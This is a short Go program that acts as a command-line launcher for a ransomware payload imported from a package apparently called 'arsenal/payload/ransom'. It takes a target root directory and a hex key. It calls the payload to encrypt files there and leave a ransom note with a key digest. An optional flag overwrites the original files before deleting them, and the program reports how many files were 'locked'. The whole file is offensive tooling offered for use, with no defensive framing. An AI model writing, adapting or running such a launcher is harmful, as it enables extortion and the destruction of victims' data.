package main

import (
	"encoding/hex"
	"flag"
	"fmt"
	"os"

	"github.com/Autumn-27/artex/arsenal/payload/ransom"
)

func main() {
	root := flag.String("root", "[PATH]", "target root")
	keyHex := flag.String("key", "[KEY_HEX]", "64 hex chars")
	wipe := flag.Bool("wipe", false, "overwrite originals before delete")
	flag.Parse()
	key, err := hex.DecodeString(*keyHex)
	if err != nil {
		fmt.Fprintln(os.Stderr, "bad key:", err)
		os.Exit(1)
	}
	n, err := ransom.Run(ransom.Config{Root: *root, Key: key, Wipe: *wipe, Note: "key digest: " + ransom.Digest(key)})
	fmt.Printf("locked=%d err=%v\n", n, err)
}
